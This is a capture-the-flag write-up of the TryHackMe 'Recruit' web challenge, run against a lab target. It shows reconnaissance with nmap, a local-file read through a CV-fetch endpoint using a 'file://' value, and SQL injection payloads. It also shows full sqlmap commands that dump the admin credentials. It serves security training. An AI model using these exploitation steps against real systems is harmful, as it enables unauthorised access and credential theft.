# Recruit

- [Room information](#room-information)
- [Solution](#solution)
- [References](#references)

## Room information

```text
Type: Challenge
Difficulty: Medium
Tags: Web
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Subscription type: Premium
Description:
Infiltrate Recruit's new portal. Map the site, hunt for flaws, and gain unauthorised access
```

Room link: [https://tryhackme.com/room/recruitwebchallenge](https://tryhackme.com/room/recruitwebchallenge)  
Writeup author link: [Cajac](https://tryhackme.com/p/Cajac)

## Solution

### Task 1: Recruit Challenge

#### Set up your virtual environment

To successfully complete this room, you'll need to set up your virtual environment. This involves starting both your AttackBox (if you're not using your VPN) and Lab Machines, ensuring you're equipped with the necessary tools and access to tackle the challenges ahead.

**Recruit** has just launched its new recruitment portal, allowing HR staff to manage candidate applications and administrators to oversee hiring decisions. While the platform appears functional, management suspects that security may have been overlooked during development. Your task is to assess the application like a real attacker, mapping its structure, abusing exposed functionality, and exploiting vulnerabilities.

Can you gain an initial foothold, escalate your access, and ultimately log in as the **administrator**?

---------------------------------------------------------------------------------------

#### Scan for services with nmap

We start by scanning the machine on all TCP-ports with `nmap` including service info and default scripts.

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$ export TARGET_IP=10.82.160.172
 
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$ sudo nmap -sC -sV -p- $TARGET_IP
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-31 12:03 +0100
Nmap scan report for 10.82.160.172
Host is up (0.039s latency).
Not shown: 65532 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 53:c4:95:66:c0:47:13:de:c2:d7:d0:88:15:1c:68:9d (RSA)
|   256 9a:fe:a4:c0:19:ed:e2:1a:bc:87:0b:81:a8:22:4f:24 (ECDSA)
|_  256 99:ed:c2:f8:3b:5a:c5:91:b9:62:a2:5f:20:01:8c:9e (ED25519)
53/tcp open  domain  ISC BIND 9.16.1 (Ubuntu Linux)
| dns-nsid: 
|_  bind.version: 9.16.1-Ubuntu
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Recruit
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 33.93 seconds
```

We have the following TCP-services running and available:

- [OpenSSH]((https://en.wikipedia.org/wiki/OpenSSH)) 8.2p1 on port 22
- ISC [BIND](https://en.wikipedia.org/wiki/BIND) 9.16.1 on port 53
- [Apache httpd](https://en.wikipedia.org/wiki/Apache_HTTP_Server) 2.4.41 on port 80

#### Analyse the web site

Manually browsing to `http://10.82.160.172/` we get a login page:

![Recruit Login Portal](Images/Recruit_Login_Portal.png)

The `Access API` links to the following documentation page:

![Recruit API Documentation](Images/Recruit_API_Documentation.png)

A basic HTTP enumeration with nmap gives us two findings:

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$ nmap -p 80 --script http-enum $TARGET_IP
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-31 12:18 +0100
Nmap scan report for 10.82.160.172
Host is up (0.038s latency).

PORT   STATE SERVICE
80/tcp open  http
| http-enum: 
|   /mail/: Mail folder
|_  /phpmyadmin/: phpMyAdmin

Nmap done: 1 IP address (1 host up) scanned in 9.87 seconds
```

Directory listing is enabled on the `/mail/`-directory and we can get a `mail.log`.

![Recruit Mail Directory](Images/Recruit_Mail_Directory.png)

```text
May 14 09:32:11 recruit-server postfix/smtpd[2143]: connect from hr-workstation.local[10.10.5.23]
May 14 09:32:12 recruit-server postfix/smtpd[2143]: 4F1A2203F: client=hr-workstation.local[10.10.5.23]
May 14 09:32:13 recruit-server postfix/cleanup[2146]: 4F1A2203F: message-id=<20240514093213.4F1A2203F@recruit.local>
May 14 09:32:13 recruit-server postfix/qmgr[1789]: 4F1A2203F: from=<hr@recruit.thm>, size=1824, nrcpt=1 (queue active)
May 14 09:32:14 recruit-server postfix/local[2151]: 4F1A2203F: to=<it-support@recruit.local>, relay=local, delay=0.34, status=sent

------------------------------------------------------------
From: HR Team <hr@recruit.thm>
To: IT Support <it-support@recruit.thm>
Date: Tue, 14 May 2024 09:32:10 +0000
Subject: Recruitment Portal Deployment Confirmation

Hi Team,

Just a quick update to confirm that the new Recruitment Portal
has been deployed successfully and is functioning as expected.

Weâ€™ve completed basic validation:
- Login page is accessible
- Candidate dashboard loads correctly
- API documentation page is live

As discussed during deployment:
- HR login credentials (username: hr) are currently stored in the application
  configuration file (config.php) for ease of access during
  the initial rollout phase.
- Administrator credentials are NOT stored in the application
  files and are securely maintained within the backend database.

Please let us know if there are any issues or if further changes
are required.

Thanks,
HR Operations
Recruitment Team
------------------------------------------------------------

May 14 09:32:14 recruit-server postfix/qmgr[1789]: 4F1A2203F: removed
```

So we have:

- A username (`hr`)
- A configuration file (`config.php`)

On `http://10.82.160.172/phpmyadmin/` we find [phpMyAdmin](https://en.wikipedia.org/wiki/PhpMyAdmin):

![Recruit phpMyAdmin Login](Images/Recruit_phpMyAdmin_Login.png)

#### Use the API to fetch the configuration file

Reading the API documentation we can see that we can fetch CVs (i.e. files) with the following:

```text
You can fetch a candidate CV using the following endpoint:
/file.php?cv=<URL>
```

Let's see if we can get the `config.php` configuration file:

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$  curl http://10.82.160.172//file.php?cv=config.php
Only local files are allowed 

┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$  curl "http://10.82.160.172//file.php?cv=file://config.php"
<?php

/*
|--------------------------------------------------------------------------
| Application Configuration
|--------------------------------------------------------------------------
*/

$APP_NAME        = 'Recruit';
$APP_ENV         = 'production';
$APP_VERSION     = '1.2.4';
$APP_DEBUG       = false;

/*
|--------------------------------------------------------------------------
| HR Credentials (Temporary – Initial Rollout Phase)
|--------------------------------------------------------------------------
| NOTE:
| These credentials are stored here temporarily for ease of access
| during the initial deployment and will be moved to the database
| in a future release.
*/

$HR_PASSWORD = 'hrpassword123';

/*
|--------------------------------------------------------------------------
| API Configuration
|--------------------------------------------------------------------------
*/

$API_ENABLED     = true;
$API_VERSION     = 'v1';


?>   
```

Success! We now have credentials: `hr:hrpassword123`

#### Get the user flag

Logging in with these credentials is the portal at `http://10.82.160.172` we get redirected to `http://10.82.160.172/dashboard.php` and see the user flag (redacted here):

![Recruit Logged In](Images/Recruit_Logged_In.png)

#### Check for SQL injection

When logged in we can search for candidates. By searching for `'` only we get the following SQL error:

```text
SQL Error:
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '%'' at line 1 
```

We capture this search request with Burp and save it to a file ()`request.txt`):

```text
GET /dashboard.php?search=%27 HTTP/1.1
Host: 10.82.160.172
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://10.82.160.172/dashboard.php
Connection: keep-alive
Cookie: PHPSESSID=p3f8fussa2mtclrrqj9jg4h0rh
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

We then run SQL-Map with this file as input:

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$ sqlmap -r request.txt 
        ___
       __H__ 
 ___ ___[']_____ ___ ___  {1.10.12#stable} 
|_ -| . [']     | .'| . | 
|___|_  [)]_|_|_|__,|  _| 
      |_|V...       |_|   https://sqlmap.org 

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 12:49:43 /2026-12-31/

[12:49:43] [INFO] parsing HTTP request from 'request.txt'
[12:49:43] [WARNING] it appears that you have provided tainted parameter values ('search='') with most likely leftover chars/statements from manual SQL injection test(s). Please, always use only valid parameter values so sqlmap could be able to run properly
are you really sure that you want to continue (sqlmap could have problems)? [y/N] y
[12:49:48] [INFO] testing connection to the target URL
[12:49:48] [WARNING] there is a DBMS error found in the HTTP response body which could interfere with the results of the tests
[12:49:48] [INFO] checking if the target is protected by some kind of WAF/IPS
[12:49:48] [INFO] testing if the target URL content is stable
[12:49:48] [INFO] target URL content is stable
[12:49:48] [INFO] testing if GET parameter 'search' is dynamic
[12:49:48] [INFO] GET parameter 'search' appears to be dynamic
[12:49:48] [INFO] heuristic (basic) test shows that GET parameter 'search' might be SQL injectable (possible DBMS: 'MySQL')
[12:49:48] [INFO] testing for SQL injection on GET parameter 'search'
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] 

for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n] 

[12:50:13] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[12:50:14] [WARNING] reflective value(s) found and filtering out
[12:50:14] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[12:50:14] [INFO] testing 'Generic inline queries'
[12:50:14] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (MySQL comment)'
[12:50:17] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (MySQL comment)'
[12:50:17] [INFO] GET parameter 'search' appears to be 'OR boolean-based blind - WHERE or HAVING clause (MySQL comment)' injectable (with --string="Bob")
[12:50:17] [INFO] testing 'MySQL >= 5.6 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (GTID_SUBSET)'
[12:50:17] [INFO] testing 'MySQL >= 5.6 OR error-based - WHERE or HAVING clause (GTID_SUBSET)'
[12:50:18] [INFO] testing 'MySQL >= 8.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (UUID_TO_BIN)'
[12:50:18] [INFO] testing 'MySQL >= 8.0 OR error-based - WHERE or HAVING clause (UUID_TO_BIN)'
[12:50:18] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[12:50:18] [INFO] testing 'MySQL >= 5.1 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[12:50:18] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)'
[12:50:18] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (BIGINT UNSIGNED)'
[12:50:18] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXP)'
[12:50:18] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (EXP)'
[12:50:18] [INFO] testing 'MySQL >= 5.7.8 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (JSON_KEYS)'
[12:50:18] [INFO] testing 'MySQL >= 5.7.8 OR error-based - WHERE or HAVING clause (JSON_KEYS)'
[12:50:18] [INFO] testing 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[12:50:18] [INFO] testing 'MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[12:50:18] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (UPDATEXML)'
[12:50:18] [INFO] testing 'MySQL >= 5.1 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (UPDATEXML)'
[12:50:18] [INFO] testing 'MySQL >= 4.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[12:50:18] [INFO] testing 'MySQL >= 4.1 OR error-based - WHERE or HAVING clause (FLOOR)'
[12:50:18] [INFO] testing 'MySQL OR error-based - WHERE or HAVING clause (FLOOR)'
[12:50:18] [INFO] testing 'MySQL >= 5.1 error-based - PROCEDURE ANALYSE (EXTRACTVALUE)'
[12:50:18] [INFO] testing 'MySQL >= 5.5 error-based - Parameter replace (BIGINT UNSIGNED)'
[12:50:18] [INFO] testing 'MySQL >= 5.5 error-based - Parameter replace (EXP)'
[12:50:18] [INFO] testing 'MySQL >= 5.6 error-based - Parameter replace (GTID_SUBSET)'
[12:50:18] [INFO] testing 'MySQL >= 5.7.8 error-based - Parameter replace (JSON_KEYS)'
[12:50:18] [INFO] testing 'MySQL >= 5.0 error-based - Parameter replace (FLOOR)'
[12:50:18] [INFO] testing 'MySQL >= 5.1 error-based - Parameter replace (UPDATEXML)'
[12:50:18] [INFO] testing 'MySQL >= 5.1 error-based - Parameter replace (EXTRACTVALUE)'
[12:50:18] [INFO] testing 'MySQL inline queries'
[12:50:18] [INFO] testing 'MySQL >= 5.0.12 stacked queries (comment)'
[12:50:18] [INFO] testing 'MySQL >= 5.0.12 stacked queries'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP - comment)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP)'
[12:50:19] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK - comment)'
[12:50:19] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 OR time-based blind (query SLEEP)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (SLEEP)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 OR time-based blind (SLEEP)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (SLEEP - comment)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 OR time-based blind (SLEEP - comment)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP - comment)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 OR time-based blind (query SLEEP - comment)'
[12:50:19] [INFO] testing 'MySQL < 5.0.12 AND time-based blind (BENCHMARK)'
[12:50:19] [INFO] testing 'MySQL > 5.0.12 AND time-based blind (heavy query)'
[12:50:19] [INFO] testing 'MySQL < 5.0.12 OR time-based blind (BENCHMARK)'
[12:50:19] [INFO] testing 'MySQL > 5.0.12 OR time-based blind (heavy query)'
[12:50:19] [INFO] testing 'MySQL < 5.0.12 AND time-based blind (BENCHMARK - comment)'
[12:50:19] [INFO] testing 'MySQL > 5.0.12 AND time-based blind (heavy query - comment)'
[12:50:19] [INFO] testing 'MySQL < 5.0.12 OR time-based blind (BENCHMARK - comment)'
[12:50:19] [INFO] testing 'MySQL > 5.0.12 OR time-based blind (heavy query - comment)'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 RLIKE time-based blind'
[12:50:19] [INFO] testing 'MySQL >= 5.0.12 RLIKE time-based blind (comment)'
[12:50:20] [INFO] testing 'MySQL >= 5.0.12 RLIKE time-based blind (query SLEEP)'
[12:50:20] [INFO] testing 'MySQL >= 5.0.12 RLIKE time-based blind (query SLEEP - comment)'
[12:50:20] [INFO] testing 'MySQL AND time-based blind (ELT)'
[12:50:20] [INFO] testing 'MySQL OR time-based blind (ELT)'
[12:50:20] [INFO] testing 'MySQL AND time-based blind (ELT - comment)'
[12:50:20] [INFO] testing 'MySQL OR time-based blind (ELT - comment)'
[12:50:20] [INFO] testing 'MySQL >= 5.1 time-based blind (heavy query) - PROCEDURE ANALYSE (EXTRACTVALUE)'
[12:50:20] [INFO] testing 'MySQL >= 5.1 time-based blind (heavy query - comment) - PROCEDURE ANALYSE (EXTRACTVALUE)'
[12:50:20] [INFO] testing 'MySQL >= 5.0.12 time-based blind - Parameter replace'
[12:50:20] [INFO] testing 'MySQL >= 5.0.12 time-based blind - Parameter replace (substraction)'
[12:50:20] [INFO] testing 'MySQL < 5.0.12 time-based blind - Parameter replace (BENCHMARK)'
[12:50:20] [INFO] testing 'MySQL > 5.0.12 time-based blind - Parameter replace (heavy query - comment)'
[12:50:20] [INFO] testing 'MySQL time-based blind - Parameter replace (bool)'
[12:50:20] [INFO] testing 'MySQL time-based blind - Parameter replace (ELT)'
[12:50:20] [INFO] testing 'MySQL time-based blind - Parameter replace (MAKE_SET)'
[12:50:20] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[12:50:20] [INFO] testing 'MySQL UNION query (NULL) - 1 to 20 columns'
[12:50:20] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[12:50:21] [INFO] testing 'MySQL UNION query (random number) - 1 to 20 columns'
[12:50:21] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[12:50:21] [INFO] target URL appears to have 4 columns in query
[12:50:22] [INFO] GET parameter 'search' is 'MySQL UNION query (random number) - 1 to 20 columns' injectable
[12:50:22] [WARNING] in OR boolean-based injection cases, please consider usage of switch '--drop-set-cookie' if you experience any problems during data retrieval
GET parameter 'search' is vulnerable. Do you want to keep testing the others (if any)? [y/N] 

sqlmap identified the following injection point(s) with a total of 167 HTTP(s) requests:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (MySQL comment)
    Payload: search=-3777' OR 9418=9418#

    Type: UNION query
    Title: MySQL UNION query (random number) - 4 columns
    Payload: search=-5403' UNION ALL SELECT CONVERT(CONCAT(0x71627a6271,0x59697475524552735a61746b6675784466595a706673664c536a446b445558566f51414e514a5259,0x7178786b71) USING utf8mb4) COLLATE utf8mb4_bin,5545,5545,5545#
---
[12:50:27] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 20.10 or 20.04 or 19.10 (focal or eoan)
web application technology: Apache 2.4.41
back-end DBMS: MySQL
[12:50:28] [INFO] fetched data logged to text files under '/home/kali/.local/share/sqlmap/output/10.82.160.172'

[*] ending @ 12:50:28 /2026-12-31/
```

We have confirmed that the application is vulnerable for both:

- Boolean-based blind SQLi
- UNION-based SQLi

#### Dump the local database

Let's continue with the UNION-based approach and enumerate databases:

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$ sqlmap -r request.txt --technique=U --dbms=mysql --dbs
        ___
       __H__ 
 ___ ___[.]_____ ___ ___  {1.10.12#stable} 
|_ -| . [']     | .'| . | 
|___|_  [.]_|_|_|__,|  _| 
      |_|V...       |_|   https://sqlmap.org 

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 12:54:10 /2026-12-31/

[12:54:10] [INFO] parsing HTTP request from 'request.txt'
[12:54:11] [WARNING] it appears that you have provided tainted parameter values ('search='') with most likely leftover chars/statements from manual SQL injection test(s). Please, always use only valid parameter values so sqlmap could be able to run properly
are you really sure that you want to continue (sqlmap could have problems)? [y/N] y
[12:54:21] [INFO] testing connection to the target URL
[12:54:21] [WARNING] there is a DBMS error found in the HTTP response body which could interfere with the results of the tests
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: UNION query
    Title: MySQL UNION query (random number) - 4 columns
    Payload: search=-5403' UNION ALL SELECT CONVERT(CONCAT(0x71627a6271,0x59697475524552735a61746b6675784466595a706673664c536a446b445558566f51414e514a5259,0x7178786b71) USING utf8mb4) COLLATE utf8mb4_bin,5545,5545,5545#
---
[12:54:21] [INFO] testing MySQL
[12:54:21] [WARNING] reflective value(s) found and filtering out
[12:54:21] [INFO] confirming MySQL
[12:54:22] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 20.04 or 19.10 or 20.10 (focal or eoan)
web application technology: Apache 2.4.41
back-end DBMS: MySQL >= 8.0.0
[12:54:22] [INFO] fetching database names
available databases [6]:
[*] information_schema
[*] mysql
[*] performance_schema
[*] phpmyadmin
[*] recruit_db
[*] sys

[12:54:22] [INFO] fetched data logged to text files under '/home/kali/.local/share/sqlmap/output/10.82.160.172'

[*] ending @ 12:54:22 /2026-12-31/
```

Ah, `recruit_db` looks promising. Let's dump its tables.

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$ sqlmap -r request.txt --technique=U --dbms=mysql -D recruit_db --tables
        ___
       __H__ 
 ___ ___[']_____ ___ ___  {1.10.12#stable} 
|_ -| . [)]     | .'| . | 
|___|_  ["]_|_|_|__,|  _| 
      |_|V...       |_|   https://sqlmap.org 

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 12:55:41 /2026-12-31/

[12:55:41] [INFO] parsing HTTP request from 'request.txt'
[12:55:41] [WARNING] it appears that you have provided tainted parameter values ('search='') with most likely leftover chars/statements from manual SQL injection test(s). Please, always use only valid parameter values so sqlmap could be able to run properly
are you really sure that you want to continue (sqlmap could have problems)? [y/N] y
[12:55:43] [INFO] testing connection to the target URL
[12:55:43] [WARNING] there is a DBMS error found in the HTTP response body which could interfere with the results of the tests
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: UNION query
    Title: MySQL UNION query (random number) - 4 columns
    Payload: search=-5403' UNION ALL SELECT CONVERT(CONCAT(0x71627a6271,0x59697475524552735a61746b6675784466595a706673664c536a446b445558566f51414e514a5259,0x7178786b71) USING utf8mb4) COLLATE utf8mb4_bin,5545,5545,5545#
---
[12:55:43] [INFO] testing MySQL
[12:55:43] [INFO] confirming MySQL
[12:55:44] [WARNING] reflective value(s) found and filtering out
[12:55:44] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 20.04 or 20.10 or 19.10 (eoan or focal)
web application technology: Apache 2.4.41
back-end DBMS: MySQL >= 8.0.0
[12:55:44] [INFO] fetching tables for database: 'recruit_db'
Database: recruit_db
[2 tables]
+------------+
| candidates |
| users      |
+------------+

[12:55:44] [INFO] fetched data logged to text files under '/home/kali/.local/share/sqlmap/output/10.82.160.172'

[*] ending @ 12:55:44 /2026-12-31/
```

We continue to dump the `users` table.

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Challenges/Medium/Recruit]
└─$ sqlmap -r request.txt --technique=U --dbms=mysql -D recruit_db -T users --dump
        ___
       __H__ 
 ___ ___[)]_____ ___ ___  {1.10.12#stable} 
|_ -| . [)]     | .'| . | 
|___|_  [(]_|_|_|__,|  _| 
      |_|V...       |_|   https://sqlmap.org 

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 12:56:34 /2026-12-31/

[12:56:34] [INFO] parsing HTTP request from 'request.txt'
[12:56:34] [WARNING] it appears that you have provided tainted parameter values ('search='') with most likely leftover chars/statements from manual SQL injection test(s). Please, always use only valid parameter values so sqlmap could be able to run properly
are you really sure that you want to continue (sqlmap could have problems)? [y/N] y
[12:56:36] [INFO] testing connection to the target URL
[12:56:36] [WARNING] there is a DBMS error found in the HTTP response body which could interfere with the results of the tests
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: UNION query
    Title: MySQL UNION query (random number) - 4 columns
    Payload: search=-5403' UNION ALL SELECT CONVERT(CONCAT(0x71627a6271,0x59697475524552735a61746b6675784466595a706673664c536a446b445558566f51414e514a5259,0x7178786b71) USING utf8mb4) COLLATE utf8mb4_bin,5545,5545,5545#
---
[12:56:36] [INFO] testing MySQL
[12:56:36] [INFO] confirming MySQL
[12:56:36] [WARNING] reflective value(s) found and filtering out
[12:56:37] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 20.10 or 19.10 or 20.04 (eoan or focal)
web application technology: Apache 2.4.41
back-end DBMS: MySQL >= 8.0.0
[12:56:37] [INFO] fetching columns for table 'users' in database 'recruit_db'
[12:56:37] [INFO] fetching entries for table 'users' in database 'recruit_db'
Database: recruit_db
Table: users
[1 entry]
+----+----------------+----------+
| id | password       | username |
+----+----------------+----------+
| 1  | admin@001admin | admin    |
+----+----------------+----------+

[12:56:37] [INFO] table 'recruit_db.users' dumped to CSV file '/home/kali/.local/share/sqlmap/output/10.82.160.172/dump/recruit_db/users.csv'
[12:56:37] [INFO] fetched data logged to text files under '/home/kali/.local/share/sqlmap/output/10.82.160.172'

[*] ending @ 12:56:37 /2026-12-31/
```

And we have the admin credentials: `admin:admin@001admin`

#### Get the admin flag

Logging in with these new credentials we get the admin flag.

![Recruit Logged In Admin](Images/Recruit_Logged_In_Admin.png)

---------------------------------------------------------------------------------------

For additional information, please see the references below.

## References

- [Apache HTTP Server - Wikipedia](https://en.wikipedia.org/wiki/Apache_HTTP_Server)
- [API - Wikipedia](https://en.wikipedia.org/wiki/API)
- [BIND - Wikipedia](https://en.wikipedia.org/wiki/BIND)
- [Burp suite - Documentation](https://portswigger.net/burp/documentation)
- [Burp suite - Homepage](https://portswigger.net/burp)
- [export - Linux manual page](https://www.man7.org/linux/man-pages/man1/export.1p.html)
- [nmap - Homepage](https://nmap.org/)
- [nmap - Linux manual page](https://linux.die.net/man/1/nmap)
- [nmap - Manual page](https://nmap.org/book/man.html)
- [Nmap - Wikipedia](https://en.wikipedia.org/wiki/Nmap)
- [OpenSSH - Wikipedia](https://en.wikipedia.org/wiki/OpenSSH)
- [phpMyAdmin - Wikipedia](https://en.wikipedia.org/wiki/PhpMyAdmin)
- [SQL injection - Wikipedia](https://en.wikipedia.org/wiki/SQL_injection)
- [sqlmap - Homepage](https://sqlmap.org/)
- [sqlmap - Kali Tools](https://www.kali.org/tools/sqlmap/)
